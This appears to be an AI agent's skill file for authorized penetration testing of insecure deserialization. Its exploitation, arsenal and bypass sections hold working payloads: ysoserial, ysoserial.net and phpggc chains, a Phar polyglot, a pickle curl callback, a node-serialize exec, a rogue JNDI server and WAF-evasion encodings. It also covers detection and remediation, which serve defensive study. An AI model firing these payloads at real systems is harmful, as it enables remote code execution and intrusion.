---
name: godmode-deserialization
description: "Insecure deserialization / object injection for authorized web and API testing across Java (ysoserial gadget chains, JNDI sinks, Java 17+ restrictions), .NET (ysoserial.net, BinaryFormatter, ViewState + machineKey including publicly disclosed keys and Badsecrets checks, Json.NET TypeNameHandling), PHP (POP chains, phpggc, phar:// on PHP <= 7.x, getMetadata() on PHP 8), React Server Components Flight (React2Shell pointer), Python (pickle/PyYAML/jsonpickle), Ruby (Marshal/YAML.load), and Node.js (node-serialize, funcster). Covers sink discovery, magic-byte/format fingerprinting, gadget-chain selection, OAST-based blind confirmation, and RCE paths. Load when you see serialized blobs (base64 rO0AB, AC ED 00 05, 0x7B TypeNameHandling, __VIEWSTATE, PK phar, pickle opcodes), a param reaching readObject/unserialize/pickle.loads/Marshal.load, or when triaging suspected CWE-502."
version: "1.2.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / API"
severity: critical
difficulty: advanced
triggers:
  - "insecure deserialization"
  - "object injection"
  - "ysoserial"
  - "java deserialization"
  - "viewstate deserialization"
  - "php pop chain"
  - "phar deserialization"
  - "pickle rce"
  - "marshal.load"
  - "cwe-502"
  - "machinekey"
  - "badsecrets"
  - "react2shell"
  - "torch.load"
tags:
  - deserialization
  - injection
  - web
  - rce
  - owasp-top-10
mitre:
  - T1190
  - T1059
cwe:
  - CWE-502
  - CWE-915
owasp:
  - "A08:2021"
  - "A08:2025"
  - "WSTG-INPV-11"
capec:
  - CAPEC-586
tools:
  - ysoserial
  - ysoserial.net
  - phpggc
  - marshalsec
  - badsecrets
  - picklescan
  - gadgetprobe
  - burp-suite
  - interactsh
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-file-upload
  - godmode-prototype-pollution
  - godmode-rce
authorization: required
sources:
  - title: "PortSwigger Web Security Academy — Insecure deserialization"
    url: "https://portswigger.net/web-security/deserialization"
    kind: docs
  - title: "OWASP WSTG — Testing for Object Injection (WSTG-INPV-11)"
    url: "https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11-Testing_for_Object_Injection"
    kind: standard
  - title: "ysoserial — Java deserialization payload generator"
    url: "https://github.com/frohoff/ysoserial"
    kind: tool
  - title: "ysoserial.net — .NET deserialization payload generator"
    url: "https://github.com/pwntester/ysoserial.net"
    kind: tool
  - title: "phpggc — PHP Generic Gadget Chains"
    url: "https://github.com/ambionics/phpggc"
    kind: tool
  - title: "Alvaro Munoz & Oleksandr Mirosh — Friday the 13th JSON Attacks (Black Hat 2017)"
    url: "https://www.blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-Json-Attacks.pdf"
    date: "2017-07"
    kind: talk
  - title: "Sam Thomas — It's a PHP Unserialization Vulnerability Jim (phar://, Black Hat 2018)"
    url: "https://i.blackhat.com/us-18/Thu-August-9/us-18-Thomas-Its-A-PHP-Unserialization-Vulnerability-Jim-But-Not-As-We-Know-It.pdf"
    date: "2018-08"
    kind: talk
  - title: "OWASP Stuttgart — Exploiting deserialization vulnerabilities in recent Java versions"
    url: "https://owasp.org/www-chapter-stuttgart/assets/slides/2024-12-10_Exploiting_deserialization_vulnerabilities_in_recent_Java_versions.pdf"
    date: "2024-12"
    kind: talk
  - title: "SANS ISC — Stealing Machine Keys for fun and profit (ViewState / ysoserial.net)"
    url: "https://isc.sans.edu/diary/32174"
    date: "2025-08"
    kind: research
  - title: "NVD — CVE-2025-53770 (SharePoint ToolShell ViewState RCE)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-53770"
    date: "2025-07"
    kind: cve
  - title: "SonicWall — CVE-2025-53690 Sitecore ViewState deserialization zero-day"
    url: "https://www.sonicwall.com/blog/critical-viewstate-deserialization-zero-day-in-sitecore-cve-2025-53690"
    date: "2025-09"
    kind: advisory
  - title: "HackTricks — Deserialization"
    url: "https://book.hacktricks.xyz/pentesting-web/deserialization"
    kind: research
  - title: "PayloadsAllTheThings — Insecure Deserialization"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization"
    kind: research
  - title: "NVD — CVE-2025-53771 (SharePoint ToolShell auth-bypass, chained with 53770)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2025-53771"
    date: "2025-07"
    kind: cve
  - title: "Google Cloud / Mandiant — Hunting Deserialization Exploits"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/hunting-deserialization-exploits"
    date: "2025"
    kind: research
  - title: "USENIX Security 2025 — Precise and Effective Gadget Chain Mining through Deserialization-Guided Call Graph Construction"
    url: "https://www.usenix.org/conference/usenixsecurity25/presentation/zhang-yiheng"
    date: "2025-08"
    kind: research
  - title: "marshalsec — JNDI/RMI/LDAP reference servers for deserialization chains"
    url: "https://github.com/mbechler/marshalsec"
    kind: tool
  - title: "Microsoft Threat Intelligence — Code injection attacks using publicly disclosed ASP.NET machine keys"
    url: "https://www.microsoft.com/en-us/security/blog/2025/02/06/code-injection-attacks-using-publicly-disclosed-asp-net-machine-keys/"
    date: "2025-02-06"
    kind: research
  - title: "Badsecrets (Black Lantern Security) — known-secret checks incl. ASP.NET ViewState"
    url: "https://github.com/blacklanternsecurity/badsecrets"
    kind: tool
  - title: "PHP 8.0 UPGRADING — Phar metadata no longer automatically unserialized (RFC phar_stop_autoloading_metadata)"
    url: "https://github.com/php/php-src/blob/PHP-8.0/UPGRADING"
    date: "2020-11"
    kind: docs
  - title: "React — Critical security vulnerability in React Server Components (CVE-2025-55182)"
    url: "https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components"
    date: "2025-12-03"
    kind: advisory
  - title: "GHunter: Universal Prototype Pollution Gadgets in JavaScript Runtimes (arXiv 2407.10812)"
    url: "https://arxiv.org/abs/2407.10812"
    date: "2024-07"
    kind: research
---

# Insecure Deserialization — Offensive Testing Methodology

Deserialization turns attacker-controlled bytes back into live objects. When the target reconstructs those objects from untrusted input, class constructors, lifecycle callbacks (`readObject`, `__wakeup`, `__destruct`, `__reduce__`), and property setters run on your terms — chaining ordinary library classes ("gadgets") into arbitrary code execution. It is one of the highest-impact web flaws: no memory-corruption skill required, just the right gadget chain for the libraries on the classpath. Modern runtimes (Java 17+, patched Json.NET, PHP 8) have narrowed the easy wins, so fingerprinting the exact stack and picking a surviving chain is the whole game.

> **Authorization:** Deserialization PoCs frequently mean direct RCE on the app host. Only test blobs within a written, authorized scope, confirm blind execution with an OAST callback before firing a command payload, and never run destructive commands to "prove it." See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Find the sink** — any place the app accepts a serialized object: cookies, hidden fields (`__VIEWSTATE`), caches, message queues, API bodies, file uploads, `X-*` headers. Fingerprint the format from magic bytes.
2. **Identify the stack & libraries** — Java vs .NET vs PHP vs Python vs Ruby vs Node; then the frameworks/libs present (they decide which gadget chains exist).
3. **Confirm it deserializes** — send a benign-but-malformed object and watch for type errors, stack traces, or behavior change. Use a DNS/HTTP OAST probe gadget first (safe, no command execution).
4. **Select a gadget chain** — generate with `ysoserial` / `ysoserial.net` / `phpggc` / `marshalsec` matching the detected libraries and versions.
5. **Prove impact safely** — OAST callback → `id`/`whoami`/`hostname` capture, screenshot. Gate anything beyond read-only.
6. **Write up** with the sink, the chain, affected versions, and the remediation (`godmode-reporting`).

---

## Reconnaissance & Surface Mapping — Fingerprint the Blob

Recognise serialized data by its leading bytes / shape:

```text
# Java (raw)        AC ED 00 05                 (hex)
# Java (base64)     rO0AB...                    (base64 of AC ED 00 05)
# Java (gzip+b64)   H4sIA...                    (gzipped stream, common in headers/cookies)
# .NET BinaryFormatter  AAEAAAD/////            (base64: AAEAAAD/////AQAAAAAAAAAM)
# .NET LosFormatter / ViewState  __VIEWSTATE=/wE...  (/wE = base64 of the FF 01 ObjectStateFormatter header:
#                    an UNENCRYPTED blob; a MAC may still be appended at the end; encrypted ViewState has no /wE)
# React RSC Flight   POST with a next-action / rsc-action-id header and "$@" / "$1:"-style references in the body
# .NET Json.NET      {"$type":"System...","$values":[...]}   TypeNameHandling marker
# PHP serialize()    O:4:"User":2:{...}  a:2:{...}  s:5:"admin";
# PHP phar           begins with a stub, ends with "GBMB" (PHAR signature magic)
# Python pickle      \x80\x04...  (protocol opcodes; often base64 gASV / gAN)
# Ruby Marshal       \x04\x08...  (base64 BAh...)
# Node node-serialize {"rce":"_$$ND_FUNC$$_function(){...}()"}
# YAML (any lang)    !!python/object  !ruby/object  !!com.example...  (tag = type instantiation)
```

Where to look: cookies and session blobs, `__VIEWSTATE`/`__EVENTVALIDATION`, hidden form fields, `Authorization`/custom headers, API JSON with `$type`/`@type`/`rce` keys, RMI/JMX/T3/IIOP ports (Java), message brokers (JMS/AMQP), and any "import/restore/cache" feature that round-trips objects. Fingerprint framework versions from error pages, JS bundles, `Server`/`X-Powered-By`, and dependency manifests if you have source.

---

## Detection & Triage

Confirm the sink deserializes **before** throwing a full chain. Decision tree per response:

```text
Tamper the blob (flip one byte / truncate) →
  ├─ ClassNotFoundException / InvalidClassException / "unserialize(): Error at offset"
  │        / "Type is not resolved for member" / UnpicklingError  → YES, it deserializes here
  ├─ 500 with a deserialization stack frame (readObject/ObjectInputStream/pickle.load) → YES
  ├─ Identical behavior / generic 400 → maybe signed/encrypted (ViewState MAC, HMAC cookie) → pivot to key attack
  └─ No change → likely not a deserialization sink; re-map
```

### Safe blind probes (no command execution)

Prefer a DNS/HTTP callback gadget to confirm execution with zero side effects:

```bash
# Java — URLDNS chain: pure DNS lookup, no RCE, works regardless of libs on classpath
java -jar ysoserial.jar URLDNS "http://<id>.oast.site" | base64 -w0
# -> submit as the cookie/field; a DNS hit to <id>.oast.site confirms readObject reached

# Java — probe which libraries/gadgets are present without RCE
#   GadgetProbe (Burp ext) brute-forces classpath classnames via URLDNS-style callbacks
```

```python
# Python — pickle that only triggers a DNS lookup (socket.gethostbyname), no shell
import pickle, base64, socket
class P:
    def __reduce__(self): return (socket.gethostbyname, ("<id>.oast.site",))
print(base64.b64encode(pickle.dumps(P())).decode())
```

A callback on `URLDNS`/`gethostbyname` proves the sink runs your object graph; only then escalate to a code-execution chain. This is the quietest, most reliable confirmation.

---

## Exploitation

### Java — ysoserial gadget chains

Chains depend entirely on what is on the classpath. Enumerate first (GadgetProbe), then pick:

```bash
# Classic chains (older/library-dependent)
java -jar ysoserial.jar CommonsCollections5 'curl http://<id>.oast.site' | base64 -w0
java -jar ysoserial.jar CommonsCollections6 'nslookup <id>.oast.site'    # no RuntimeExec filter reliance
java -jar ysoserial.jar CommonsBeanutils1 'id'          # NOTE: TemplatesImpl-based; fails on JDK 16+ targets (below)
java -jar ysoserial.jar Groovy1 'id'
java -jar ysoserial.jar Hibernate1 'id'
java -jar ysoserial.jar Jdk7u21 'id'                    # pure-JDK, no 3rd-party lib needed (<=7u21)
java -jar ysoserial.jar ROME 'id'
```

**Modern JDK targets:** TemplatesImpl/Translet-based chains (CommonsBeanutils1, CommonsCollections2/3/4, and others that load bytecode through `com.sun.org.apache.xalan.internal.xsltc.trax`) fail on JDK 16+ because strong encapsulation (JEP 396/403) stops access to that unexported `java.xml` package; ScriptEngine (Nashorn) payloads fail from JDK 15 (JEP 372). Prefer `Runtime.exec`-terminal chains such as CommonsCollections5/6, and generate payloads on JDK 8/11 or with `--add-opens` (that fixes your generator, not the target). Signed wrappers only move the problem to key secrecy: GoAnywhere MFT (CVE-2025-10035, <= 7.8.3) deserialized a `SignedObject` from its License Servlet once the signature checked out.

Encoding matters by transport: raw bytes to a socket, base64 for cookies/fields, URL-encode in params, gzip+base64 where the app expects compressed streams.

```bash
# Common transport shapes
java -jar ysoserial.jar CommonsCollections6 'id' | gzip | base64 -w0   # gzip+b64
java -jar ysoserial.jar CommonsCollections6 'id' | xxd -p | tr -d '\n' # hex
```

**JNDI/LDAP sinks (modern high-value):** when a chain reaches `InitialContext.lookup()` or a JSON lib resolves `JdbcRowSetImpl`, point it at an attacker LDAP/RMI server (marshalsec / rogue-jndi) to load a remote factory → RCE. Mind JDK trustURLCodebase hardening (default off in recent JDKs) — prefer local-classpath gadget deserialization payloads (e.g. `BeanFactory`/`ELProcessor`, Tomcat `C3P0`) over remote-codebase when codebase loading is blocked.

```bash
# Rogue JNDI server for Log4Shell-style / fastjson JdbcRowSet sinks (authorized lab)
# marshalsec README syntax: marshalsec.jndi.(LDAP|RMI)RefServer <codebase>#<class> [<port>]
# It returns a REMOTE-codebase reference (the JVM fetches Exploit.class from <codebase>), so it only works
# where trustURLCodebase is still true; for hardened JDKs use a server that returns a local-factory
# reference (BeanFactory/ELProcessor style) instead.
java -cp marshalsec-<ver>-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://<you>:8000/#Exploit" 1389
```

### .NET — ysoserial.net

```bash
# BinaryFormatter / LosFormatter / SoapFormatter / NetDataContractSerializer sinks
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "nslookup <id>.oast.site" -o base64
ysoserial.exe -f LosFormatter    -g TextFormattingRunProperties -c "cmd /c whoami" -o base64
# Json.NET with TypeNameHandling != None (Friday-the-13th JSON Attacks)
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "nslookup <id>.oast.site" -o raw
```

**ViewState RCE (when you have the machineKey):** if `validationKey`/`decryptionKey` are known, leaked, or default, forge a `__VIEWSTATE` that deserializes to RCE. This is the mechanism behind the 2025 SharePoint "ToolShell" and Sitecore incidents.

```bash
# Generate a signed/encrypted ViewState payload using the target's machine keys
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "nslookup <id>.oast.site" \
  --generator=<__VIEWSTATEGENERATOR value> \
  --validationkey=<hex> --validationalg=SHA1 \
  --decryptionkey=<hex> --decryptionalg=AES
# Then POST as __VIEWSTATE. Harvest keys from web.config, LFI, or a dropped ASPX "key-leaker".
```

Detection of key exposure: IIS defaults enable ViewState MAC but leave `Auto` encryption effectively off; a disclosed `web.config`/machineKey turns ViewState into a direct deserialization channel (SANS ISC). Add `--path=<page>` and `--apppath=<app>` (or `--islegacy` for the .NET 4.0 algorithm) when `__VIEWSTATEGENERATOR` is missing.

**Known-key check first (no gadget needed).** Microsoft Threat Intelligence (2025-02-06) found over 3,000 ASP.NET machine keys published in documentation and code repositories, and saw one used in December 2024 to inject the Godzilla framework through ViewState. So harvest `__VIEWSTATE` + `__VIEWSTATEGENERATOR` and test them against public-key corpora before anything else:

```bash
badsecrets <viewstate> <generator> https://target.example/page.aspx   # URL needed for .NET 4.5 / IsolateApps key derivation
badsecrets --url https://target.example/page.aspx                     # URL mode
```
A match proves forgeability on its own and is reportable; confirm with a DNS-only ysoserial.net ViewState payload only if the RoE allows it. Sitecore CVE-2025-53690 (XM/XP through 9.0) was this pattern with the sample machine key from deployment documentation.

**.NET target triage:** in .NET 9 the in-box `BinaryFormatter` throws in all cases (only an unsupported compatibility package restores it), so on .NET 9+ apps look at Json.NET `TypeNameHandling`, `DataContractSerializer`/XAML and MessagePack Typeless; .NET Framework 4.x products (SharePoint, WSUS, Veeam, Exchange) still expose `BinaryFormatter`/`SoapFormatter`/`LosFormatter`. Watch for allow-listed wrapper classes that run a second, blocklist-based binder: Veeam's CVE-2024-40711 fix was bypassed with `DataSet`-derived classes (CVE-2025-23120, per watchTowr).

### PHP — POP chains, phpggc, and phar://

```bash
# Generate a framework POP chain (Laravel, Symfony, Monolog, Guzzle, WordPress, Drupal, etc.)
phpggc -l                                   # list available chains
phpggc Laravel/RCE9 system id               # object injection into unserialize()
phpggc Monolog/RCE1 system 'id' -b          # base64 output
```

**phar:// without `unserialize()` (PHP <= 7.x)** — on PHP 7.x and earlier the serialized metadata inside a Phar is deserialized whenever a filesystem function touches a `phar://` path (`file_exists`, `fopen`, `getimagesize`, `md5_file`, `is_file`, `stat`). Smuggle a Phar as an "image" upload, then trigger a path-touching function pointing at it:

```bash
# Build a polyglot Phar whose metadata is a POP-chain object, disguised with an image header
phpggc -pj /path/to/real.jpg -o evil.jpg -f Monolog/RCE1 system id   # JPEG/PHAR polyglot (-pj takes a real JPEG)
# Upload as evil.jpg; then trigger a function that stats phar://.../evil.jpg/x
#   e.g. a thumbnail/preview feature calling getimagesize("phar://.../evil.jpg")
```

**PHP 8.0+:** Phar metadata is no longer unserialized automatically (PHP 8.0 UPGRADING; RFC "phar_stop_autoloading_metadata"), so the filesystem-function triggers above do nothing. A phar sink on PHP 8 exists only where code calls `Phar::getMetadata()` / `PharFileInfo::getMetadata()` on an attacker-supplied archive (that method now takes unserialize options such as `['allowed_classes' => false]`). Fingerprint the PHP version before claiming a phar finding. Overlap with `godmode-file-upload` for delivery.

**Typed-object construction from JSON** is a deserialization sink too: Magento's web API instantiated classes from nested JSON (constructor arguments and setters) without an allow-list; in "SessionReaper" (CVE-2025-54236, Adobe Commerce <= 2.4.8-p2 and older lines) researchers chained that to a session-file unserialize. Check JSON-to-object mappers for reachable setters on session/config classes.

### Python — pickle / PyYAML / jsonpickle

```python
# pickle RCE (any pickle.loads/pickle.load on untrusted input == RCE)
import pickle, base64, os
class E:
    def __reduce__(self):
        return (os.system, ("curl http://<id>.oast.site",))
print(base64.b64encode(pickle.dumps(E())).decode())
```

```yaml
# PyYAML yaml.load() without SafeLoader (legacy default == RCE)
!!python/object/apply:os.system ["nslookup <id>.oast.site"]
!!python/object/apply:subprocess.check_output [["id"]]
```

Also watch `jsonpickle.decode`, `dill`, `joblib`, `numpy.load(allow_pickle=True)`, and ML model files (`.pkl`, `.pt`, `.h5`, `.joblib`) — model-loading pipelines are a current, high-value pickle sink. PyTorch < 2.6.0: `torch.load(..., weights_only=True)` was itself RCE-able (CVE-2025-32434); 2.6.0+ defaults to `weights_only=True`, so look for explicit `weights_only=False`. A clean scanner result is not proof: picklescan <= 0.0.30 had bypasses (e.g. CVE-2025-10155).

### Ruby — Marshal / YAML

```ruby
# YAML.load (pre-3.1 unsafe default) / Marshal.load universal gadget (Universal RCE gadget in Ruby <= 2.x/3.x on certain gems)
# Generate with a known universal deserialization gadget (e.g. the well-documented
# Ruby 3.x "universal gadget" using Gem::Requirement / Net::* classes).
# Payload is a Marshal/YAML blob; confirm with a DNS callback first.
```

Use the maintained public Ruby universal deserialization gadget for the target's Ruby/gem version rather than copying a stale one — the class graph changes between releases. `YAML.load` is safe by default from Psych 4 (Ruby 3.1); each Ruby release since 3.1 has killed earlier Marshal chains, and elttam reported a new universal `Marshal.load` chain for Ruby 3.3 through 4.0.x (2026-08-14, https://www.elttam.com/blog/ruby-4-0-universal-rce-deserialization-gadget-chain) — match the chain to the exact version.

### Node.js

```javascript
// node-serialize / funcster "IIFE in a function property" — unserialize() invokes it
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('nslookup <id>.oast.site')}()"}
```

Also see `godmode-prototype-pollution` for the JS-native class of object-manipulation bugs that reach gadgets without a classic serializer.

**React Server Components ("React2Shell", CVE-2025-55182):** pre-auth RCE from unsafe deserialization of Flight payloads sent to Server Function endpoints in `react-server-dom-webpack/-parcel/-turbopack` 19.0.0, 19.1.0, 19.1.1 and 19.2.0 (fixed 19.0.1 / 19.1.2 / 19.2.1); apps that support RSC can be exposed without defining Server Functions. Safe check: version inventory plus passive markers (`next-action` / `rsc-action-id` headers); a version match with RSC exposed is reportable without firing a public PoC. Detail: `godmode-nextjs-rsc`.

---

## Current Techniques & Recent CVEs

Keep this table dated and sourced; verify every CVE against the vendor advisory / NVD before citing it in a report.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-07 | **ViewState deserialization RCE** (CVE-2025-53770, "ToolShell") — forge `__VIEWSTATE` after leaking IIS/ASP.NET machine keys via dropped ASPX | On-prem SharePoint Server | Actively exploited; patch-bypass of CVE-2025-49704/49706; chain uses ysoserial.net once keys known — NVD, SANS ISC, Mandiant |
| 2025-07 | **ToolShell auth-bypass** (CVE-2025-53771) — spoof `Referer` to `/_layouts/SignOut.aspx` to reach `ToolPane.aspx` unauthenticated, then drop a key-leaker ASPX | On-prem SharePoint Server | Chained with 53770 for unauth RCE; the pair are patch-bypass variants of the July-8 chain — NVD, Rapid7/Trellix |
| 2025-12 | **React2Shell** (CVE-2025-55182) — RSC Flight deserialization, pre-auth RCE | `react-server-dom-*` 19.0.0–19.2.0, Next.js App Router and other RSC frameworks | react.dev advisory 2025-12-03; `godmode-nextjs-rsc` |
| 2025-10 | **CVE-2025-59287 — WSUS** unauthenticated deserialization RCE | Windows Server Update Service, Windows Server 2012–2025 | CVE record (Microsoft); BinaryFormatter-class sink in a .NET Framework service |
| 2025-09 | **ViewState zero-day** (CVE-2025-53690) — exploited via a *publicly known / sample* machineKey left in config | Sitecore XM/XP through 9.0 | SonicWall advisory; rotate keys, remove sample configs |
| 2025-09 | **CVE-2025-10035 — GoAnywhere MFT License Servlet** `SignedObject` deserialization (needs a validly forged license-response signature) | Fortra GoAnywhere MFT <= 7.8.3 | CVE record; a signature check before `getObject()` only shifts trust to the key |
| 2025-09 | **CVE-2025-54236 "SessionReaper"** — nested typed-object construction → session takeover / RCE chain | Adobe Commerce 2.4.9-alpha2, 2.4.8-p2, 2.4.7-p7, 2.4.6-p12, 2.4.5-p14, 2.4.4-p15 and earlier | CVE record (CWE-20, session takeover); RCE chain per Searchlight Cyber |
| 2025-04 | **CVE-2025-32434 — PyTorch** `torch.load(weights_only=True)` RCE | PyTorch <= 2.5.1 (fixed 2.6.0) | CVE record |
| 2025-03 | **CVE-2025-23120 — Veeam B&R** blocklist bypass after CVE-2024-40711 | Veeam Backup & Replication 12.3 and earlier v12 (domain user) | CVE record; watchTowr write-up |
| 2025-02 | **3,000+ publicly disclosed ASP.NET machine keys** used for ViewState code injection (Godzilla, Dec 2024) | any ASP.NET app with a copied key | Microsoft Threat Intelligence 2025-02-06; test with Badsecrets |
| 2025-08 | **Automated gadget-chain mining (FLASH)** — deserialization-guided call-graph construction finds new, deeper Java chains than manual auditing | Any JVM app with a serialization sink | USENIX Security 2025 (Zhang et al.) — the gadget surface keeps growing; patching one lib ≠ safe |
| 2024-12 | **Java 17+ gadget survival** — `CommonsBeanutils1` broken by default under Java 17; most ysoserial sinks funnel through a few `Runtime.exec`/template sinks still reachable | Modern JVM apps | OWASP Stuttgart 2024 talk — pick chains that survive module/reflection restrictions |
| 2024-07 | **GHunter** — prototype-pollution gadgets found in the Node.js and Deno runtimes themselves (not a serializer bug) | Node.js, Deno | arXiv 2407.10812 — see `godmode-prototype-pollution` |
| ongoing | **ML pickle supply chain** — malicious `.pkl`/`.pt`/`.joblib`/`.h5` executes on `load()`; model hubs are a live delivery channel | Python ML pipelines | treat any model load of untrusted files as RCE; `picklescan`/`fickling` to triage |
| ongoing | **phar:// polyglots** — Phar metadata deserialized by filesystem functions, delivered as image uploads | PHP <= 7.x with `phar://` reachable (PHP 8.0+: only explicit `getMetadata()`) | Sam Thomas, BH 2018; PHP 8.0 UPGRADING; pair with `godmode-file-upload` |

---

## Payload Arsenal

The generators above cover the common path. The **full, copy-paste arsenal** — the Java ysoserial chain-selection matrix (which chain survives which JDK/lib version), JNDI/LDAP/RMI rogue-server recipes, the .NET formatter×gadget grid and ViewState forging command, phpggc chain picks per framework + phar polyglot delivery, Python pickle/PyYAML/jsonpickle/ML-model payloads, Ruby universal gadgets, Node node-serialize/funcster, and OAST-only safe probes per language — is in [`arsenal.md`](arsenal.md) in this skill folder. Load it to pick a chain for the exact detected stack.

High-signal selection:

```bash
# Java — safe probe first (DNS only, no RCE), then a surviving chain
java -jar ysoserial.jar URLDNS "http://<id>.oast.site" | base64 -w0
java -jar ysoserial.jar CommonsCollections6 'nslookup <id>.oast.site' | base64 -w0
java -jar ysoserial.jar CommonsCollections6 'id' | gzip | base64 -w0     # gzip+b64 transport
# .NET — BinaryFormatter / Json.NET / ViewState
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "nslookup <id>.oast.site" -o base64
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "nslookup <id>.oast.site" -o raw
# PHP — framework POP chain + phar polyglot delivery
phpggc Monolog/RCE1 system 'nslookup <id>.oast.site' -b
phpggc -pj /path/to/real.jpg -o evil.jpg Monolog/RCE1 system id      # PHP <= 7.x wrapper triggers only
```
```python
import pickle,base64,os                                  # Python pickle RCE
class E:
    def __reduce__(self): return (os.system,("curl http://<id>.oast.site",))
print(base64.b64encode(pickle.dumps(E())).decode())
```

## WAF / Filter / Defense Bypass

Each bypass is tied to the defense it defeats; the **full Bypass Playbook** — encoding/compression layering, signature-byte evasion per format, ViewState MAC/encryption blind spots, classname-allowlist (ObjectInputFilter/JEP290 / Json.NET `SerializationBinder`) bypass via permitted gadget classes, phar:// sidestep of `unserialize` rules, and JNDI codebase-restriction workarounds — is in [`bypasses.md`](bypasses.md).

```text
# Encoding layers — match the transport the app decodes:
base64 → gzip+base64 → hex → URL-encode → double-URL-encode
# Java: gzip the stream (many cookie/header sinks gunzip first) to dodge rO0AB / AC ED signatures
# .NET: Json.Net $type can be split/obfuscated; ViewState is MAC/encrypted so signature WAFs miss it entirely
# PHP: phar:// delivery sidesteps "unserialize" WAF rules because no unserialize() call appears in the request
# Allow-list bypass: if a resolver-type allow-list filters by classname, look for a permitted class that
#   itself deserializes again under a weaker binder (Veeam CVE-2024-40711 -> CVE-2025-23120, DataSet subclasses)
```

Signature-based WAFs key on `rO0AB`, `AAEAAAD`, `_$$ND_FUNC$$_`, `!!python/object`. Compression and alternate encodings defeat most of these; craft against the observed behavior, don't spray.

---

## Proving Impact (Safe PoC)

- **Confirm with OAST only first** — `URLDNS` (Java), `gethostbyname` (Python), DNS-only callback. A DNS hit proves execution with no command run.
- **Then capture one benign fact** — `id`, `whoami`, `hostname`, `/etc/hostname` contents exfiltrated via the OAST channel. Screenshot the request + the callback with timestamp.
- **Never** run destructive, persistence, or lateral-movement commands as "proof." Note that any RCE here is irreversible by nature — treat the first command as the finding.
- For ViewState/key-leak findings, prove you can forge a valid blob (benign callback) rather than dumping secrets.

---

## Detection / Defender View

- **In logs:** inbound blobs with deserialization magic bytes (`rO0AB`, `AAEAAAD/////`, `O:`-prefixed PHP, `\x80\x04` pickle); 500s with `ObjectInputStream`/`readObject`/`unserialize`/`pickle`/`Marshal.load` frames; outbound DNS/LDAP/RMI to unfamiliar hosts right after a deserialize (gadget callbacks); child processes (`cmd`, `sh`, `powershell`, `nslookup`) spawned by the app/w3wp/java process.
- **Signatures/queries:** WAF/IDS rules for Java (`AC ED 00 05`, `rO0`), .NET (`AAEAAAD`), node-serialize (`_$$ND_FUNC$$_`), YAML `!!python/object`. ViewState MAC failures: Windows Application log **Event ID 1316** (source ASP.NET), whose message carries health-monitoring "Event code: 4009 ... Viewstate verification failed". Audit reads of `web.config`/`machine.config` (Event ID 4663) by anything but the app pool, per Microsoft's 2025-02 guidance. EDR: `w3wp.exe`/`java`/`php-fpm` → shell spawn.
- **Hunt:** deserialization endpoints receiving unusually large/compressed inputs; app service account making DNS or LDAP queries; new ASPX files in SharePoint/IIS webroots (ToolShell pattern); unexpected classes resolved by type-name-handling JSON parsers.

## Remediation

- **Do not deserialize untrusted input.** Use data-only formats (JSON/Protobuf) with schema validation and *no* polymorphic type resolution.
- **Java:** prefer not to use native serialization; if unavoidable, enforce `ObjectInputFilter` (JEP 290) allow-lists, keep the JVM patched, and remove unneeded gadget libraries from the classpath. Disable JNDI remote-codebase loading (`com.sun.jndi.*.object.trustURLCodebase=false`, default in recent JDKs).
- **.NET:** avoid `BinaryFormatter`/`LosFormatter`/`NetDataContractSerializer` (in .NET 9 the in-box BinaryFormatter always throws; .NET Framework 4.x still ships it); set Json.NET `TypeNameHandling = None`; **enforce ViewState MAC + encryption and rotate `machineKey`**, never copy keys from documentation or repos, and check yours against Microsoft's published hashes of disclosed keys. After a compromise, rotation alone is not enough — investigate for persistence.
- **React/Next.js:** upgrade `react-server-dom-*` to 19.0.1 / 19.1.2 / 19.2.1 or later and the framework to its patched line (react.dev advisory).
- **PHP:** never `unserialize()` untrusted input (use `json_decode`); if required, pass `['allowed_classes' => false]`; disable/scope `phar://` exposure and validate uploads (`godmode-file-upload`).
- **Python:** never `pickle.loads` untrusted data; use `yaml.safe_load`; set `numpy.load(..., allow_pickle=False)`; sign/verify model artifacts; PyTorch >= 2.6 with `weights_only=True`, prefer safetensors, and treat picklescan (>= 0.0.31) as a secondary control.
- **Ruby/Node:** use `YAML.safe_load` / `JSON.parse`; never `Marshal.load` or `node-serialize.unserialize` untrusted input.
- **Everywhere:** least-privilege service accounts, egress filtering (block app-initiated DNS/LDAP/RMI), and dependency pinning to drop known gadget libraries.

## Engagement Cheatsheet

```bash
# 1. fingerprint the blob
echo "$BLOB" | base64 -d | xxd | head          # AC ED? AAEAAAD? O:? \x80?
# 2. confirm safely (no RCE)
java -jar ysoserial.jar URLDNS "http://<id>.oast.site" | base64 -w0     # Java
# 3. enumerate libs (Burp GadgetProbe) then pick a surviving chain
# 4. generate the real chain for the detected stack
java -jar ysoserial.jar CommonsCollections6 'nslookup <id>.oast.site' | base64 -w0
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "nslookup <id>.oast.site" -o raw
phpggc Monolog/RCE1 system 'nslookup <id>.oast.site' -b
# 5. prove impact with OAST + one benign command, screenshot, write up with remediation
```

## Pitfalls & OPSEC

- **Chain selection is version-sensitive** — a chain that works on Java 8 may be dead on Java 17 (`CommonsBeanutils1`), and lib minor versions change gadget availability. Enumerate, don't guess.
- **Signed/encrypted blobs** (ViewState MAC, HMAC cookies) can't be forged without the key — pivot to key disclosure (config leak, LFI, default keys) before attempting the chain.
- **URLDNS confirms a sink but not RCE** — a positive DNS hit means the object graph ran; you still need a code-execution chain for impact.
